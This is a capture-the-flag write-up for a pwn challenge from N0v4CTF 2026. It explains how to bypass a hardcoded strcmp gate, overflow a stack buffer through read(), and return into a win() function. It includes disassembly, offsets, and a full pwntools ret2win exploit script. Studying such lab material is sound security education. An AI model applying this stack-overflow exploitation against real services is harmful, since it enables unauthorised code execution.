---
title: eazy eazy eazy men
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Non-PIE ELF with a strcmp gate guarding an read() stack overflow. The flag-looking string in .rodata is a decoy printed on the failure path; the intended route is to pass the gate and ret2win.
summary: N0v4CTF 2026 · strcmp gate, a decoy flag in .rodata, ret2win
solver: w6rst
points: 500
files:
  - chall
checksec:
  relro: Partial
  canary: false
  nx: false
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The binary is a 64-bit ET_EXEC (no PIE), dynamically linked, with an executable stack (`GNU_STACK RWE`) and partial RELRO.

`vuln()` is easy to read from the disassembly:

```asm title="vuln() — disassembly"
40126b  lea rax, "Name Name..." ; puts
401289  call printf("> ")
4012a1  call fgets(buf, 0x20, stdin)       ; buf at rbp-0x60
4012b7  call strcspn(buf, "\n")            ; strip newline
4012d2  call strcmp(buf, "r3tn3c")
4012d9  je   4012f4                        ; equal -> overflow path
4012db  lea rax, "Flag is: NVR{0hhh_b4by_v3ry_g00d}"
4012e5  call puts
4012ef  call exit(1)
4012f4  ... puts("Talk Talk ...???")
40132c  call read(0, buf+0x20, 0xc8)        ; buf-0x40, 0xc8 bytes
401332  leave
401333  ret
```


The challenge text hints at both traps: "don't let sweet lies blind you" refers to the fake flag, and "a door locked with carelessness" is the `strcmp` gate that is trivially bypassed once you know the literal.

`win()` prints a banner and calls `system("cat flag.txt")`, so it is a classic ret2win.

## Vulnerability

The input gate is not a security boundary: `"r3tn3c"` is a constant in `.rodata`, and sending it takes the branch to the second `read()`.

That second `read` is the bug: it writes `0xc8` (200) bytes into a buffer starting at `rbp-0x40`, while the stack frame only reserves space up to `rbp`. That overwrites the saved `rbp` and the return address.

Offsets:

```text title="stack offsets"
buffer start         rbp-0x40
saved rbp            rbp+0x00   -> 0x40 bytes into the write
return address       rbp+0x08   -> 0x48 bytes into the write
```


There is no stack canary, so the return address can be replaced directly.

## Exploitation

1. Read the first `> ` prompt, send `r3tn3c` (line-oriented, so `sendlineafter`).
2. Read the second `> ` prompt and send `0x48` bytes of padding followed by `win()`.
3. An extra `ret` gadget goes before `win()`.

The extra `ret` is not cosmetic. `win()` calls `system`, which reaches `movaps` instructions that require 16-byte alignment. Returning straight into `win` leaves `rsp` misaligned and the process dies inside libc **after** the first `puts`, which looks like "the exploit half-worked". Inserting a plain `ret` shifts `rsp` by 8 and fixed it; verified locally by comparing the output with and without the gadget.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './chall'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

offset = 0x48
ret = 0x40101a          

io = start()

payload = flat(
    b'A' * offset,
    p64(ret),
    p64(elf.sym['win']),
)

sla(b'> ', b'r3tn3c')
sa(b'> ', payload)

io.interactive()
```

